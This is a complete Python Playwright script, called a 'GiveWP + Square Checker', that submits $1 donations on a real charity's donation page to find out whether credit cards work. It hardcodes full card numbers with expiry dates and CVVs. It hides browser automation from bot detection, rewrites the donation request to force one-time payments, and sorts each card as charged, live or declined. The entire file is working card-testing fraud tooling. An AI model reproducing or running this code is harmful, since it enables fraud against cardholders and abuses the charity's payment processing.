#!/usr/bin/env python3
# ============================================================
#  main.py — GiveWP + Square Checker (multi-card, paste, postal)
# ============================================================

import asyncio
import os
import re
import sys
import time

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

DEFAULT_URL = "https://www.andrewscenter.com/donate/"

CARDS = [
    "5405344138117744|05|2027|775",
    "4400661609374092|01|2029|351",
    "5523428061732954|06|2030|967",
    "5312600292350088|08|2030|986",
]


class GiveWPSquareChecker:
    def __init__(self, target_url, timeout=180, headless=True,
                 user_agent=None, proxy=None, debug=True):
        self.target_url = target_url
        self.timeout = timeout
        self.headless = headless
        self.proxy = proxy
        self.debug = debug
        self.ua = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36"
        )

    def _log(self, msg):
        if self.debug:
            print(f"[GW] {msg}", flush=True)

    async def _submit_async(self, card_number, exp_month, exp_year, cvv,
                             email="wafabro657@gmail.com",
                             first_name="Brop", last_name="Wafa",
                             address1="W23 W 236th Ave",
                             address2="Kensington Gardens",
                             city="Schneider", state="CA", zip_code="90011",
                             amount="1"):
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR",
                    "message": "playwright not installed"}

        exp_str = f"{int(exp_month):02d}/{str(exp_year)[-2:]}"
        ws_endpoint = os.environ.get("PLAYWRIGHT_WS_ENDPOINT")

        async with async_playwright() as pw:
            if ws_endpoint:
                self._log("connecting to remote browser")
                browser = await pw.chromium.connect(ws_endpoint)
            else:
                launch_args = [
                    "--no-sandbox", "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage", "--disable-gpu",
                    "--disable-software-rasterizer", "--disable-extensions",
                    "--single-process", "--no-zygote",
                    "--disable-blink-features=AutomationControlled",
                    "--window-size=540,1170",
                ]
                launch_kwargs = {"headless": self.headless, "args": launch_args}
                if self.proxy:
                    launch_kwargs["proxy"] = {"server": self.proxy}
                browser = await pw.chromium.launch(**launch_kwargs)

            try:
                ctx = await browser.new_context(
                    user_agent=self.ua,
                    viewport={"width": 540, "height": 1170},
                    locale="en-US",
                    timezone_id="America/New_York",
                    device_scale_factor=2, is_mobile=True, has_touch=True,
                )
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
                """)

                page = await ctx.new_page()
                captured = {"nonce": None}
                response_data = {"checkout_response": None}

                async def on_request(req):
                    if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                        try:
                            post = req.post_data
                            if post:
                                m = re.search(r'"(cnon:[^"]+)"', post)
                                if m:
                                    captured["nonce"] = m.group(1)
                                    self._log(f"[NONCE] {captured['nonce'][:40]}...")
                        except Exception:
                            pass

                async def on_response(resp):
                    try:
                        if "givewp-route=donate" in resp.url:
                            body = await resp.text()
                            response_data["checkout_response"] = body
                            self._log(f"[API] body: {body[:1500]}")
                    except Exception:
                        pass

                async def intercept_donate(route):
                    request = route.request
                    if "givewp-route=donate" in request.url and request.method == "POST":
                        post_data = request.post_data or ""
                        
                        modified = re.sub(
                            r'(name="donationType"\r\n\r\n)[^\r\n]+',
                            r'\1single',
                            post_data
                        )
                        modified = re.sub(
                            r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+',
                            r'\1one-time',
                            modified
                        )
                        modified = re.sub(
                            r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+',
                            r'\g<1>1',
                            modified
                        )
                        modified = re.sub(
                            r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+',
                            r'\g<1>0',
                            modified
                        )
                        
                        if modified != post_data:
                            self._log("[INTERCEPT] forced single/one-time")
                            await route.continue_(post_data=modified)
                        else:
                            await route.continue_()
                    else:
                        await route.continue_()

                page.on("request", on_request)
                page.on("response", on_response)
                await page.route("**/givewp-route=donate*", intercept_donate)

                self._log(f"navigating → {self.target_url}")
                await page.goto(self.target_url,
                                wait_until="domcontentloaded",
                                timeout=self.timeout * 1000)
                await page.wait_for_timeout(5000)

                # find GiveWP iframe
                give_frame = None
                for _ in range(30):
                    for f in page.frames:
                        fu = (f.url or "")
                        if "givewp-route=donation-form-view" in fu and "form-id=1720" in fu:
                            give_frame = f
                            break
                    if give_frame:
                        break
                    await page.wait_for_timeout(500)

                if not give_frame:
                    for f in page.frames:
                        if "givewp-route=donation-form-view" in (f.url or ""):
                            give_frame = f
                            break

                if not give_frame:
                    return {"ok": False, "status": "ERROR",
                            "message": "GiveWP iframe not found"}

                self._log(f"GiveWP iframe: {give_frame.url[:100]}")

                # STEP 0: amount
                self._log("=== STEP 0: amount ===")

                for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click()
                            await give_frame.wait_for_timeout(200)
                            await loc.fill("")
                            await give_frame.wait_for_timeout(200)
                            await loc.type(amount, delay=50)
                            await give_frame.wait_for_timeout(500)
                            self._log(f"amount typed")
                            break
                    except Exception:
                        continue

                await give_frame.wait_for_timeout(1500)

                self._log("clicking Donate now → step 1")
                for sel in [
                    'button[type="submit"]:has-text("Donate now")',
                    'button:has-text("Donate now")',
                    'button[type="submit"]',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0:
                            if await btn.is_enabled():
                                await btn.click(timeout=10000)
                                self._log("clicked")
                                break
                    except Exception:
                        continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    try:
                        visible = await give_frame.evaluate("""
                            () => {
                                const steps = document.querySelectorAll('.givewp-donation-form__step');
                                for (const step of steps) {
                                    if (step.className.includes('--visible') && !step.className.includes('--start')) {
                                        if (step.querySelector('input[name="firstName"]')) return true;
                                    }
                                }
                                return false;
                            }
                        """)
                        if visible:
                            self._log("step 1 loaded")
                            break
                    except Exception:
                        pass

                # STEP 1: personal info
                self._log("=== STEP 1: personal info ===")

                for sel, val, label in [
                    ('input[name="firstName"]', first_name, "firstName"),
                    ('input[name="lastName"]', last_name, "lastName"),
                    ('input[name="email"]', email, "email"),
                ]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await give_frame.wait_for_timeout(100)
                            await loc.type(val, delay=30)
                            self._log(f"{label} filled")
                    except Exception as e:
                        self._log(f"{label} error: {e}")

                await give_frame.wait_for_timeout(1500)

                self._log("clicking Continue → step 2")
                for sel in [
                    'button[type="submit"]:has-text("Continue")',
                    'button:has-text("Continue")',
                    'button[type="submit"]',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0:
                            if await btn.is_enabled():
                                await btn.click(timeout=10000)
                                self._log("clicked")
                                break
                    except Exception:
                        continue

                for i in range(20):
                    await give_frame.wait_for_timeout(1000)
                    try:
                        visible = await give_frame.evaluate("""
                            () => {
                                const steps = document.querySelectorAll('.givewp-donation-form__step');
                                for (const step of steps) {
                                    if (step.className.includes('--visible')) {
                                        if (step.querySelector('input[name="address1"]')) return true;
                                    }
                                }
                                return false;
                            }
                        """)
                        if visible:
                            self._log("step 2 loaded")
                            break
                    except Exception:
                        pass

                await give_frame.wait_for_timeout(2000)

                # STEP 2: address
                self._log("=== STEP 2: address ===")

                try:
                    await give_frame.select_option('select[name="country"]', "US", timeout=5000)
                    self._log("country = US")
                except Exception:
                    pass

                await give_frame.wait_for_timeout(2000)

                for sel, val, label in [
                    ('input[name="address1"]', address1, "address1"),
                    ('input[name="address2"]', address2, "address2"),
                    ('input[name="city"]', city, "city"),
                    ('input[name="zip"]', zip_code, "zip"),
                ]:
                    try:
                        loc = give_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await give_frame.wait_for_timeout(100)
                            await loc.fill("")
                            await loc.type(val, delay=30)
                            self._log(f"{label} filled")
                    except Exception:
                        pass

                try:
                    state_sel = give_frame.locator('select[autocomplete="address-level1"]').first
                    if await state_sel.count() > 0:
                        await state_sel.select_option(state, timeout=5000)
                        self._log(f"state = {state}")
                except Exception:
                    pass

                await give_frame.wait_for_timeout(1000)

                try:
                    await give_frame.check('input#square', timeout=5000)
                    self._log("gateway = square")
                except Exception:
                    pass

                await give_frame.wait_for_timeout(3000)

                # card iframe
                self._log("=== card iframe ===")

                card_frame = None
                for _ in range(30):
                    for f in give_frame.child_frames:
                        if "single-card-" in (f.name or "") or "single-card-element" in (f.url or ""):
                            card_frame = f
                            break
                    if card_frame:
                        break
                    await give_frame.wait_for_timeout(500)

                if not card_frame:
                    return {"ok": False, "status": "ERROR",
                            "message": "card iframe not found"}

                self._log(f"card iframe found")

                # fill card using paste (insert_text)
                async def try_fill(selectors, value, label):
                    for sel in selectors:
                        try:
                            loc = card_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await card_frame.wait_for_timeout(200)
                                await loc.fill("")
                                await card_frame.wait_for_timeout(100)
                                await page.keyboard.insert_text(value)
                                await card_frame.wait_for_timeout(300)
                                await loc.blur()
                                await card_frame.wait_for_timeout(500)
                                self._log(f"{label} filled (paste)")
                                return True
                        except Exception:
                            continue
                    return False

                await try_fill(['#cardNumber', 'input[name="cardNumber"]'], card_number, "card")
                await try_fill(['#expirationDate', 'input[name="expirationDate"]'], exp_str, "expiry")
                await try_fill(['#cvv', 'input[name="cvv"]'], cvv, "cvv")

                # wait for postal code to appear (after CVV)
                await card_frame.wait_for_timeout(1000)

                postal_filled = False
                postal_selectors = [
                    '#postalCode',
                    'input[name="postalCode"]',
                    'input[name="postal_code"]',
                    'input[autocomplete="postal-code"]',
                    'input[placeholder*="postal" i]',
                    'input[placeholder*="zip" i]',
                    'input[id*="postal" i]',
                    'input[id*="zip" i]',
                ]
                for sel in postal_selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            if await loc.is_visible():
                                await loc.click()
                                await card_frame.wait_for_timeout(200)
                                await page.keyboard.insert_text(zip_code)
                                await card_frame.wait_for_timeout(300)
                                await loc.blur()
                                self._log(f"postal filled = {zip_code}")
                                postal_filled = True
                                break
                    except Exception:
                        continue

                if not postal_filled:
                    self._log("postal code not found (may not be required)")

                await card_frame.wait_for_timeout(1000)

                # wait for nonce (max 15s)
                self._log("waiting for nonce...")
                nonce_found = False
                for i in range(15):
                    await give_frame.wait_for_timeout(1000)
                    if captured["nonce"]:
                        self._log(f"nonce captured: {captured['nonce'][:40]}...")
                        nonce_found = True
                        break
                    try:
                        val = await give_frame.evaluate("""
                            () => {
                                const inputs = document.querySelectorAll('input');
                                for (const inp of inputs) {
                                    if (inp.name && inp.name.includes('square-card-nonce') && inp.value) {
                                        return inp.value;
                                    }
                                }
                                return null;
                            }
                        """)
                        if val:
                            captured["nonce"] = val
                            self._log(f"nonce in form: {val[:40]}...")
                            nonce_found = True
                            break
                    except Exception:
                        pass

                if not nonce_found:
                    self._log("no nonce after 15s")
                    # continue anyway — maybe form submits without nonce in hidden input

                await give_frame.wait_for_timeout(1000)

                # FINAL SUBMIT
                self._log("=== FINAL SUBMIT ===")

                submitted = False
                for sel in [
                    'button[type="submit"]:has-text("Donate now")',
                    'button[type="submit"]',
                    'button:has-text("Donate now")',
                ]:
                    try:
                        btn = give_frame.locator(sel).first
                        if await btn.count() > 0:
                            if await btn.is_enabled():
                                await btn.click(timeout=10000)
                                submitted = True
                                self._log("submitted")
                                break
                    except Exception:
                        continue

                if not submitted:
                    return {"ok": False, "status": "ERROR",
                            "message": "submit button not found"}

                # wait for response (max 60s)
                for i in range(60):
                    await page.wait_for_timeout(1000)
                    if response_data["checkout_response"]:
                        break

                # CLASSIFY
                if response_data["checkout_response"]:
                    try:
                        import json as _json
                        j = _json.loads(response_data["checkout_response"])
                        success = j.get("success", False)
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})

                        if success:
                            return {"ok": True, "status": "CHARGE",
                                    "message": "CHARGE 1.00$",
                                    "error_code": None,
                                    "nonce": captured["nonce"]}

                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                inner_match = re.search(r"'([A-Z_]+)'", msg)
                                inner_code = inner_match.group(1) if inner_match else code

                                if inner_code == "INSUFFICIENT_FUNDS":
                                    return {"ok": True, "status": "LIVE",
                                            "message": "INSUFFICIENT_FUNDS",
                                            "error_code": inner_code,
                                            "detail": msg,
                                            "nonce": captured["nonce"]}

                                return {"ok": False, "status": "DECLINED",
                                        "message": inner_code,
                                        "error_code": inner_code,
                                        "detail": msg,
                                        "nonce": captured["nonce"]}

                        return {"ok": False, "status": "DECLINED",
                                "message": str(data)[:200],
                                "nonce": captured["nonce"]}
                    except Exception as e:
                        self._log(f"parse error: {e}")

                return {"ok": False, "status": "DECLINED",
                        "message": "no response captured",
                        "nonce": captured["nonce"]}

            finally:
                await browser.close()

    def check_card(self, ccx, **kwargs):
        t0 = time.time()
        if not HAS_PLAYWRIGHT:
            return {"ok": False, "status": "ERROR", "message": "playwright not installed",
                    "card": ccx, "elapsed": 0.0}

        parts = ccx.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"ok": False, "status": "ERROR", "message": "invalid card format",
                    "card": ccx, "elapsed": 0.0}
        card_number, exp_month, exp_year, cvv = (p.strip() for p in parts[:4])

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(
                self._submit_async(card_number, exp_month, exp_year, cvv, **kwargs)
            )
            loop.close()
        except Exception as e:
            return {"ok": False, "status": "ERROR",
                    "message": f"exception: {str(e)[:150]}",
                    "card": ccx, "elapsed": round(time.time() - t0, 2)}

        result["card"] = ccx
        result["elapsed"] = round(time.time() - t0, 2)
        return result


def main():
    url = (sys.argv[1] if len(sys.argv) > 1 else "").strip() or os.environ.get("TARGET_URL", "").strip() or DEFAULT_URL
    
    if len(sys.argv) > 2:
        cards = [sys.argv[2].strip()]
    else:
        env_cards = os.environ.get("CARDS", "").strip()
        if env_cards:
            cards = [c.strip() for c in env_cards.split(",") if c.strip()]
        else:
            cards = CARDS

    print(f"Checking: {url}")
    print(f"Cards: {len(cards)}")
    print("-" * 60)

    results = []
    for i, card in enumerate(cards, 1):
        print(f"\n{'='*60}")
        print(f"[{i}/{len(cards)}] {card}")
        print(f"{'='*60}")
        
        gw = GiveWPSquareChecker(url, debug=True, headless=True)
        result = gw.check_card(card)
        result["card"] = card
        results.append(result)
        
        print(f"\nResult: {result.get('status')} | {result.get('message')}")
        print(f"Time: {result.get('elapsed')}s")
        
        if result.get('status') == "CHARGE":
            print("✅ CHARGE FOUND! Stopping.")
            break

    # summary
    print(f"\n\n{'='*60}")
    print("SUMMARY")
    print(f"{'='*60}")
    for r in results:
        status = r.get('status', '?')
        emoji = {"CHARGE": "✅", "LIVE": "🔶", "DECLINED": "❌", "ERROR": "⚠️"}.get(status, "❓")
        print(f"{emoji} {r.get('card')} → {status} | {r.get('message', '')[:80]}")


if __name__ == "__main__":
    main()
